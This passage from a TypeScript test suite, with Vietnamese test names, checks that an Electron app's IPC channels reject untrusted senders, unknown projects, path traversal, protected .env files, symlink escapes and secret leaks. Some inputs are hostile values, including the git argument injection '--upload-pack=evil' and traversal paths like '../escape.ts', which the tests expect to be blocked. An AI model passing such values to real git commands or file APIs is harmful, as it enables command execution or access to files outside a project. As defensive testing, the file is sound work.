    expect(await invokeAs(appEvent, 'agent:set-workspace-trust', 'p1', false))
      .toMatchObject({ ok: true, data: { trusted: false, level: 'restricted' } })

    expect(await invokeAs({}, 'agent:reopen-approval', 'p1', 'req-1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:reopen-approval', 'p1', ''))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    // @tools.policy, @approval.preview, @diagram.validate qua agent:preview-context
    const ctxRes = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'tools_policy' },
      { kind: 'approval_preview', feedback: 'Chỉ sửa hàm foo' },
      { kind: 'diagram_validate', source: 'flowchart TD\nA --> B' }
    ])
    expect(ctxRes).toMatchObject({
      ok: true,
      data: {
        allowed: [
          { kind: 'tools_policy', reference: 'tools.policy' },
          { kind: 'approval_preview', reference: 'approval.preview' },
          { kind: 'diagram_validate', reference: 'diagram.validate' }
        ]
      }
    })

    // M2.4: study:investigations, study:save-investigation, study:delete-investigation, graph:evidence XOR, @investigation, @playbook.preview
    expect(await invokeAs({}, 'study:investigations', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'study:investigations', '../bad'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'study:investigations', 'p1'))
      .toMatchObject({ ok: true, data: [] })
    expect(await invokeAs(appEvent, 'study:save-investigation', 'p1', {
      title: 'Hỏi về verifyFlow',
      status: 'open',
      hypothesis: 'verifyFlow trả về 1',
      questions: [{ id: 'q1', text: 'Có nhánh 0?', open: true }],
      evidence: [],
      old_content: '',
      new_content: 'verifyFlow trả về 1'
    })).toMatchObject({ ok: true, data: { id: 'inv-1', project_id: 'p1', title: 'Hỏi về verifyFlow' } })
    expect(await invokeAs(appEvent, 'study:save-investigation', 'p1', null))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'study:delete-investigation', 'p1', ''))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    expect(await invokeAs(appEvent, 'graph:evidence', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:evidence', 'p1', {
      fromBlock: 'b1',
      toBlock: 'b2',
      claim: 'trộn lẫn'
    })).toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:evidence', 'p1', {
      claim: { claim_id: 'c1', text: 'Hàm verifyFlow' }
    })).toMatchObject({ ok: true, data: { ok: true } })

    const m24Ctx = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'investigation' },
      { kind: 'investigation', investigationId: 'inv-priv' },
      { kind: 'playbook_preview', playbookKind: 'architecture' }
    ])
    expect(m24Ctx).toMatchObject({
      ok: true,
      data: {
        allowed: [
          { kind: 'investigation', reference: 'investigation', label: 'Public Inv' },
          { kind: 'playbook_preview', reference: 'playbook.preview:architecture' }
        ],
        excluded: [
          { reference: 'investigation:inv-priv' }
        ]
      }
    })
    expect(JSON.stringify(m24Ctx)).not.toContain('secret/hidden.ts')
  })

  it('M3.1b: kiểm tra biên IPC và an toàn cho G022–G033', async () => {
    // M3.1b: các kênh IPC mới (arch-metrics, lsp diagnostics/rules, semantic-search explore/chunks/slices,
    // api-routes cross-service/drift/contract, screens props/events, graph-pages diagram/* & story, agent G033 + 4 @mentions)
    expect(await invokeAs({}, 'graph:arch-metrics', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph:arch-metrics', '../escape', {}))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:arch-metrics', 'p1', { metric: 'invalid_metric' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:simulate-hide', 'p1', { hiddenNodeIds: 'not-array' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:coupling', 'p1', { scope: 'bad_scope' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:hyperedges', 'p1', { limit: 0 }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    expect(await invokeAs(appEvent, 'graph:evidence', 'p1', { view: 'diagram_diff', diagramSource: 'flowchart TD\nA-->B', diagramFormat: 'mermaid' }))
      .toMatchObject({ ok: true, data: { ok: true } })
    expect(await invokeAs(appEvent, 'graph:evidence', 'p1', { view: 'diagram_diff', diagramSource: 'A-->B', claim: 'conflict' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', '', { mode: 'cst', file: '../escape.ts' }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', '', { mode: 'cst', file: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'graph:ast-search', 'p1', '', { mode: 'cst', file: 'a.ts', line: 1, utf16Col: 0 }))
      .toMatchObject({ ok: true, data: { mode: 'cst' } })

    // LSP unified diagnostics & rules evaluation
    expect(await invokeAs({}, 'lsp:unified-diagnostics', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'lsp:unified-diagnostics', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'lsp:unified-diagnostics', 'p1', { file: '../escape.ts' }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'lsp:unified-diagnostics', 'p1', { file: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'lsp:unified-diagnostics', 'p1', { sources: ['lsp', 'ast_rule'] }))
      .toMatchObject({ ok: true, data: { scope: 'project' } })
    expect(await invokeAs(appEvent, 'lsp:evaluate-rules', 'p1', { rules: [] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'lsp:evaluate-rules', 'p1', { rules: [{ id: 'r1' }], files: ['../secret.ts'] }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'lsp:evaluate-rules', 'p1', { rules: [{ id: 'r1' }], files: ['a.ts'], runTests: true }))
      .toMatchObject({ ok: true, data: { mode: 'rules', rules_evaluated: 1 } })

    // Semantic search chunks / explore / slices / health / query
    expect(await invokeAs({}, 'semantic-search:explore', 'p1', { query: 'auth' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'semantic-search:explore', 'nope', { query: 'auth' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'semantic-search:chunks', 'p1', { file: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'semantic-search:explore', 'p1', { query: 'auth', include_tests: false }))
      .toMatchObject({ ok: true, data: { has_more: false } })
    expect(await invokeAs(appEvent, 'semantic-search:health', 'p1'))
      .toMatchObject({ ok: true, data: { status: 'ok' } })
    expect(await invokeAs(appEvent, 'semantic-search:query', 'p1', { query: 'auth' }))
      .toMatchObject({ ok: true, data: { has_more: false } })
    const savedSlice = await invokeAs(appEvent, 'semantic-search:save-slice', 'p1', {
      query: 'auth',
      mode: 'hybrid',
      scope: 'all',
      index_fingerprint: 'fp-1'
    }) as { ok: boolean; data: { id: string } }
    expect(savedSlice.ok).toBe(true)
    expect(await invokeAs(appEvent, 'semantic-search:slices', 'p1'))
      .toMatchObject({ ok: true, data: [expect.objectContaining({ id: savedSlice.data.id })] })
    expect(await invokeAs(appEvent, 'semantic-search:delete-slice', 'p1', savedSlice.data.id))
      .toMatchObject({ ok: true })

    // Screens & API routes M3 extensions
    expect(await invokeAs({}, 'api-routes:cross-service', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'api-routes:list', 'p1', { drift: true }))
      .toMatchObject({ ok: true, data: { opts: { drift: true } } })
    expect(await invokeAs(appEvent, 'api-routes:sequence', 'p1', 'route-1', { full: true, includeContract: true }))
      .toMatchObject({ ok: true, data: { opts: { full: true, includeContract: true } } })
    expect(await invokeAs(appEvent, 'api-routes:cross-service', 'p1'))
      .toMatchObject({ ok: true, data: { stats: { total_channels: 0 } } })
    expect(await invokeAs(appEvent, 'screens:bundle', 'p1', { lang: 'vi', sections: 'props', includeEvents: true }))
      .toMatchObject({ ok: true, data: { opts: { lang: 'vi', sections: 'props', includeEvents: true } } })
    expect(await invokeAs(appEvent, 'screens:components', 'p1', { lang: 'vi', includeEvents: true }))
      .toMatchObject({ ok: true, data: { opts: { lang: 'vi', includeEvents: true } } })

    // Graph-pages diagram & story
    expect(await invokeAs({}, 'graph-pages:diagram-plan', 'p1', { intent: 'flow' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-plan', 'nope', { intent: 'flow' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-plan', 'p1', { intent: 'trace login' }))
      .toMatchObject({ ok: true, data: { kind: 'architecture' } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-diff', 'p1', { diagramSource: 'flowchart TD\nA-->B', diagramFormat: 'mermaid' }))
      .toMatchObject({ ok: true, data: { format: 'mermaid' } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-draft-save', 'p1', 'diag-1', {
      diagram_id: 'diag-1',
      mode: 'movable',
      node_positions: { A: { x: 10, y: 20 } },
      updated_at: 1_700_000_000_000
    })).toMatchObject({ ok: true, data: { saved: true } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-draft-load', 'p1', 'diag-1'))
      .toMatchObject({ ok: true, data: { diagram_id: 'diag-1', mode: 'movable' } })
    expect(await invokeAs(appEvent, 'graph-pages:diagram-draft-clear', 'p1', 'diag-1'))
      .toMatchObject({ ok: true, data: { cleared: true } })
    expect(await invokeAs(appEvent, 'graph-pages:story', 'p1', { lang: 'vi' }))
      .toMatchObject({ ok: true, data: { project_id: 'p1' } })

    // Agent G033 & 4 new @mentions
    expect(await invokeAs({}, 'agent:runtime-capabilities', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:runtime-capabilities', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:runtime-capabilities', 'p1'))
      .toMatchObject({ ok: true, data: { runtime: 'nex', thread_model_isolation: true } })
    expect(await invokeAs(appEvent, 'agent:usage-details', 'p1'))
      .toMatchObject({ ok: true, data: { total: { costUsd: null } } })
    expect(await invokeAs(appEvent, 'agent:preview-compaction', 'p1', { reserveTokens: 2048 }))
      .toMatchObject({ ok: true, data: { copyBasedSafe: true } })
    expect(await invokeAs(appEvent, 'agent:execute-compaction', 'p1', { reserveTokens: 2048 }))
      .toMatchObject({ ok: true, data: { copyBasedSafe: true, compacted: true } })

    const m31Ctx = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'runtime_capabilities' },
      { kind: 'session_usage' },
      { kind: 'context_compaction' },
      { kind: 'diagram_plan', intent: 'Vẽ luồng đăng nhập' }
    ])
    expect(m31Ctx).toMatchObject({
      ok: true,
      data: {
        allowed: [
          { kind: 'runtime_capabilities', reference: 'runtime.capabilities' },
          { kind: 'session_usage', reference: 'session.usage' },
          { kind: 'context_compaction', reference: 'context.compaction' },
          { kind: 'diagram_plan', reference: 'diagram.plan' }
        ]
      }
    })
  })

  it('chặn tham số xấu và kiểm ranh giới bảo mật cho kênh M3.2-int (taint, memory annotations, debug runtime-trace/traceback, c4/infra/stack, agent G034 & @session.delivery)', async () => {
    const frame = {}
    const appEvent = { sender: { mainFrame: frame }, senderFrame: frame }
    const invokeAs = (event: unknown, channel: string, ...args: unknown[]) => h.handlers.get(channel)!(event, ...args)

    // 1. Taint (G028)
    expect(await invokeAs({}, 'graph:taint-trace', 'p1', { sources: ['req.body'], sinks: ['db.query'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph:taint-trace', 'nope', { sources: ['req.body'], sinks: ['db.query'] }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'graph:taint-slice', 'p1', { file: '../escape.ts', line: 1, direction: 'backward' }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'graph:taint-slice', 'p1', { file: '.env', line: 1, direction: 'backward' }))
      .toMatchObject({ ok: false, error: { code: 'protected_source' } })
    expect(await invokeAs(appEvent, 'graph:taint-slice', 'p1', { file: 'secret/hidden.ts', line: 1, direction: 'backward' }))
      .toMatchObject({ ok: false, error: { code: 'protected_source' } })
    expect(await invokeAs(appEvent, 'graph:taint-trace', 'p1', { sources: ['req.body'], sinks: ['db.query'] }))
      .toMatchObject({ ok: true, data: { verdict: 'NO_FLOW' } })
    expect(await invokeAs(appEvent, 'graph:taint-slice', 'p1', { file: 'a.ts', line: 1, direction: 'both' }))
      .toMatchObject({ ok: true, data: { direction: 'both' } })
    expect(await invokeAs(appEvent, 'graph:taint-simulate', 'p1', {
      sources: ['req.body'],
      sinks: ['db.query'],
      rules: [{ id: 'r1', function_name: 'clean', enabled: true }]
    })).toMatchObject({ ok: true, data: { simulated: true } })

    // 2. Flow motifs, neighbors(view=database), section(includeContributions)
    expect(await invokeAs(appEvent, 'graph:flow-motifs', 'p1', { flowAId: 0 }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:flow-motifs', 'p1', { flowAId: 1, flowBId: 2, hideTest: true }))
      .toMatchObject({ ok: true, data: { flow_a_id: 1, flow_b_id: 2 } })
    expect(await invokeAs(appEvent, 'graph:neighbors', 'p1', { node: 'n1', view: 'evil' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:neighbors', 'p1', { node: 'n1', view: 'database' }))
      .toMatchObject({ ok: true, data: { nodes: [] } })
    expect(await invokeAs(appEvent, 'graph:section', 'p1', 'doc-1', { includeContributions: true }))
      .toMatchObject({ ok: true, data: { contributions: [] } })

    // 3. Memory annotations & sources contributions (G030)
    expect(await invokeAs({}, 'memory:annotations:list', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'memory:annotations:list', '../nope', {}))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:annotations:create', 'p1', { rel_path: '../escape.ts', line: 1, body: 'note' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:annotations:create', 'p1', { rel_path: '/abs/secret.ts', line: 1, body: 'note' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:annotations:create', 'p1', { rel_path: 'a.ts', line: 0, body: 'note' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:annotations:create', 'p1', { rel_path: 'a.ts', line: 1, body: 'note', shared: 'yes' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:annotations:rebind', 'p1', { annotationId: 'ann-1', targetLine: 0 }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'sources:contributions', 'p1', { name: '../secret' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:recall', 'p1', { scope: 'annotations', as_of: -5 }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'memory:recall', 'p1', { scope: 'lessons', as_of: 100, known_at: 200 }))
      .toMatchObject({ ok: true, data: { memories: [] } })

    // 4. Debug runtime trace & traceback (G029)
    expect(await invokeAs({}, 'debug:runtime-trace-runs', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'debug:runtime-trace-runs', '../nope'))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'debug:runtime-trace-preview', 'nope', { filePath: 'trace.json' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'debug:runtime-trace-import', 'p1', { run_id: 'r1', file_path: 'trace.json', opt_in: false }))
      .toMatchObject({ ok: false, error: { code: 'opt_in_required' } })
    expect(await invokeAs(appEvent, 'debug:runtime-trace-preview', 'p1', { filePath: '../trace.json' }))
      .toMatchObject({ ok: false, error: { code: 'outside_project' } })
    expect(await invokeAs(appEvent, 'debug:runtime-trace-preview', 'p1', { filePath: '.env' }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    expect(await invokeAs(appEvent, 'debug:traceback-investigate', 'p1', {
      rawTraceback: 'Traceback:\n  File "a.py", line 1',
      selectedCandidates: { 0: '../outside.py' }
    })).toMatchObject({ ok: false, error: { code: 'outside_project' } })

    // 5. C4 / Infra / Stack M3.2 extensions (G027)
    expect(await invokeAs(appEvent, 'c4:get', 'p1', { projection: 'invalid' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'c4:get', 'p1', { projection: 'deployment', level: 'container', lang: 'vi' }))
      .toMatchObject({ ok: true })
    expect(await invokeAs(appEvent, 'infra:get', 'p1', { view: 'invalid' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'infra:get', 'p1', { view: 'deployment', lang: 'vi' }))
      .toMatchObject({
        ok: true,
        data: {
          env_refs: [expect.objectContaining({ key: 'PORT', source_file: '.env.example', value_redacted: true })]
        }
      })
    expect(await invokeAs(appEvent, 'stack:get', 'p1', { sections: ['usage', 'deprecations'], lang: 'vi' }))
      .toMatchObject({ ok: true })

    // 6. Agent G034 (fork/rewind/delivery) & @session.delivery / @session.branch_preview
    expect(await invokeAs({}, 'agent:preview-branch', 'p1', { sessionId: 's1' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'agent:preview-branch', 'nope', { sessionId: 's1' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:preview-branch', 'p1', { sessionId: 's1', forkPolicy: 'bogus' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:fork-session-options', 'nope', { sessionId: 's1' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:fork-session-options', 'p1', { sessionId: 's1', forkPolicy: 'bogus' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'agent:rewind-session', 'p1', 'msg-1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_owner' } })
    expect(await invokeAs(appEvent, 'agent:enqueue-delivery', 'p1', { kind: 'steer', text: 'hi' }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_owner' } })
    expect(await invokeAs(appEvent, 'agent:delivery-state', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'agent:delivery-state', 'p1'))
      .toMatchObject({ ok: true, data: { items: [] } })

    const m32Ctx = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'session_delivery' },
      { kind: 'branch_preview' }
    ])
    expect(m32Ctx).toMatchObject({
      ok: true,
      data: {
        allowed: [
          { kind: 'session_delivery', reference: 'session.delivery' },
          { kind: 'branch_preview', reference: 'session.branch_preview' }
        ]
      }
    })
  })

  it('M3.3-int: kiểm tra ranh giới NEXGRAPH_EXPORT_ROOT, symlink, traversal cho export:offline / quality-gate và @diagram.review / @export.preview', async () => {
    expect(await invokeAs({}, 'export:quality-check', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'export:quality-check', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'export:preview-manifest', 'p1', { scope: { kind: 'all' } }))
      .toMatchObject({ ok: true, data: { external_network_requests: 0, private_marker_count: 0 } })

    expect(await invokeAs({}, 'export:offline', 'p1', { formats: ['html'] }))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'export:offline', 'nope', { formats: ['html'] }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'export:offline', 'p1', { formats: ['bogus'] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })

    const exportSandbox = join(h.userData, 'offline-export-sandbox')
    const outsideDir = join(h.userData, 'outside-export-dir')
    const nestedDir = join(exportSandbox, 'bundle-1')
    const symlinkTarget = join(exportSandbox, 'linked-out')
    mkdirSync(nestedDir, { recursive: true })
    mkdirSync(outsideDir, { recursive: true })
    symlinkSync(outsideDir, symlinkTarget, process.platform === 'win32' ? 'junction' : 'dir')

    const prevRoot = process.env.NEXGRAPH_EXPORT_ROOT
    process.env.NEXGRAPH_EXPORT_ROOT = exportSandbox
    try {
      expect(await invokeAs(appEvent, 'export:offline', 'p1', { formats: ['html'], outDir: '../outside-export-dir' }))
        .toMatchObject({ ok: false, error: { code: 'outside_project' } })
      expect(await invokeAs(appEvent, 'export:offline', 'p1', { formats: ['html'], outDir: outsideDir }))
        .toMatchObject({ ok: false, error: { code: 'outside_project' } })
      expect(await invokeAs(appEvent, 'export:offline', 'p1', { formats: ['html'], outDir: 'linked-out' }))
        .toMatchObject({ ok: false, error: { code: 'outside_project' } })
      expect(await invokeAs(appEvent, 'export:offline', 'p1', { formats: ['html', 'handout'], outDir: 'bundle-1' }))
        .toMatchObject({
          ok: true,
          data: {
            cancelled: false,
            results: expect.arrayContaining([
              expect.objectContaining({ format: 'html' }),
              expect.objectContaining({ format: 'handout' })
            ])
          }
        })
    } finally {
      if (prevRoot === undefined) delete process.env.NEXGRAPH_EXPORT_ROOT
      else process.env.NEXGRAPH_EXPORT_ROOT = prevRoot
    }

    const m33Ctx = await invokeAs(appEvent, 'agent:preview-context', 'p1', [
      { kind: 'diagram_review' },
      { kind: 'export_preview' }
    ])
    expect(m33Ctx).toMatchObject({
      ok: true,
      data: {
        allowed: [
          { kind: 'diagram_review', reference: 'diagram.review' },
          { kind: 'export_preview', reference: 'export.preview' }
        ]
      }
    })

    // Không nuốt lỗi 5xx của Engine khi @diagram.review thất bại
    h.reviewDiagramError = Object.assign(new Error('Engine 500 boom'), { status: 500, code: 'internal_error' })
    try {
      expect(await invokeAs(appEvent, 'agent:preview-context', 'p1', [{ kind: 'diagram_review' }]))
        .toMatchObject({ ok: false, error: { code: 'internal' } })
    } finally {
      h.reviewDiagramError = null
    }

    // Kiểm bảo mật export:cancel
    expect(await invokeAs({}, 'export:cancel', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'export:cancel', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'export:cancel', 'p1'))
      .toMatchObject({ ok: true, data: false })
  })

  it('M4.1-int: kiểm tra ranh giới sender, unknown_project, Git ref injection và lọc protected_path cho G035/G036', async () => {
    expect(await invokeAs({}, 'graph:arch-rules:get', 'p1'))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'graph:arch-rules:get', 'nope'))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'graph:arch-rules:check', 'p1', { scope: { files: ['../secret.ts'] } }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:arch-baseline:save', 'p1', { rule_set_hash: 'bad-hash', scope: {}, violations: [] }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'graph:arch-baseline:get', 'p1', { rule_set_hash: 'a'.repeat(64) }))
      .toMatchObject({ ok: true, data: null })
    expect(await invokeAs(appEvent, 'report:dead-code', 'p1', { mode: 'invalid' }))
      .toMatchObject({ ok: false, error: { code: 'bad_param' } })
    expect(await invokeAs(appEvent, 'report:dead-code', 'p1', { mode: 'full', include_exempted: true, include_clones: true }))
      .toMatchObject({ ok: true, data: { mode: 'full' } })

    expect(await invokeAs({}, 'git:hotspots', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'git:hotspots', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'git:arch-delta', 'p1', { base: '--upload-pack=evil' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_ref' } })
    expect(await invokeAs(appEvent, 'arch:delta', 'p1', { head: '-bad' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_ref' } })
    expect(await invokeAs(appEvent, 'git:arch-delta', 'p1', { base: 'main', head: 'HEAD', scope: 'src' }))
      .toMatchObject({
        ok: true,
        data: {
          status: 'ok',
          comparable: true,
          scope: 'src',
          new_cycle_link: false,
          summary: {
            added_blocks: 1,
            removed_blocks: 0,
            changed_blocks: 0,
            added_links: 1,
            removed_links: 0,
            changed_links: 0,
            new_reverse_links: 0,
            new_cycle_links: 0
          }
        }
      })

    const archDeltaRes = await invokeAs(appEvent, 'arch:delta', 'p1', { base: 'main', head: 'HEAD', scope: 'src' })
    expect(archDeltaRes).toMatchObject({
      ok: true,
      data: {
        comparable: true,
        new_cycle_link: false,
        summary: { added_blocks: 1, added_links: 1, removed_links: 0, changed_links: 0, new_reverse_links: 0, new_cycle_links: 0 }
      }
    })
    const archDeltaData = dataOf<{ added_blocks: Array<{ id: string; files?: string[] }>; added_links: Array<{ from: string; to: string }> }>(archDeltaRes)
    expect(archDeltaData.added_blocks.map((b) => b.id)).toEqual(['dir:src'])
    expect(archDeltaData.added_blocks[0].files).toEqual(['src/a.ts'])
    expect(archDeltaData.added_links.map((l) => `${l.from}->${l.to}`)).toEqual(['dir:src->dir:db'])
    expect(await invokeAs(appEvent, 'arch:delta', 'nope', { base: 'main', head: 'HEAD' }))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'git:arch-delta', 'p1', { base: 'shallow_base', head: 'HEAD' }))
      .toMatchObject({ ok: true, data: { status: 'shallow_clone', comparable: false } })
    expect(await invokeAs(appEvent, 'arch:delta', 'p1', { base: 'shallow_base', head: 'HEAD' }))
      .toMatchObject({ ok: true, data: { status: 'shallow_clone', comparable: false } })

    const hsRes = await invokeAs(appEvent, 'git:hotspots', 'p1', { scope: 'src', window: '90d' })
    expect(hsRes).toMatchObject({ ok: true, data: { shallow_clone: true, history_limited: true } })
    expect((dataOf<{ hotspots: Array<{ file: string }> }>(hsRes)).hotspots.map((x) => x.file)).toEqual(['src/a.ts'])

    expect(await invokeAs(appEvent, 'git:cochange-partners', 'p1', { files: ['.env'] }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })
    const ccRes = await invokeAs(appEvent, 'git:cochange-partners', 'p1', { files: ['src/a.ts'], minCoChanges: 2 })
    expect(ccRes).toMatchObject({ ok: true })
    expect((dataOf<{ missing_partners: Array<{ partner_file: string }> }>(ccRes)).missing_partners.map((x) => x.partner_file)).toEqual(['src/b.ts'])
  })

  it('M4.2-int: kiểm tra bảo mật verify:run mở rộng, verify:doc-drift và không lộ giá trị bí mật YAML/JSON', async () => {
    expect(await invokeAs({}, 'verify:doc-drift', 'p1', {}))
      .toMatchObject({ ok: false, error: { code: 'forbidden_sender' } })
    expect(await invokeAs(appEvent, 'verify:doc-drift', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'verify:doc-drift', 'p1', { base: '--upload-pack=evil' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_ref' } })
    expect(await invokeAs(appEvent, 'verify:doc-drift', 'p1', { files: ['.env'] }))
      .toMatchObject({ ok: false, error: { code: 'protected_path' } })

    const driftRes = await invokeAs(appEvent, 'verify:doc-drift', 'p1', { scope: 'working', includeOk: false })
    expect(driftRes).toMatchObject({
      ok: true,
      data: {
        comparable: true,
        summary: { missing_target: 0, renamed: 0, unindexed: 0, conflict: 1, yaml_json_key_drift: 1 }
      }
    })
    expect(JSON.stringify(driftRes)).not.toContain('SUPER_SECRET_LEAK_123')
    const driftItems = (dataOf<{ items: Array<{ doc_file: string; yaml_json_key_drift?: { values_redacted: boolean } }> }>(driftRes)).items
    expect(driftItems.map((it) => it.doc_file)).toEqual(['config/settings.yaml'])
    expect(driftItems[0].yaml_json_key_drift?.values_redacted).toBe(true)

    expect(await invokeAs(appEvent, 'verify:run', 'nope', {}))
      .toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invokeAs(appEvent, 'verify:run', 'p1', { base: '-bad' }))
      .toMatchObject({ ok: false, error: { code: 'invalid_ref' } })
    expect(await invokeAs(appEvent, 'verify:run', 'p1', { scope: '../outside' }))
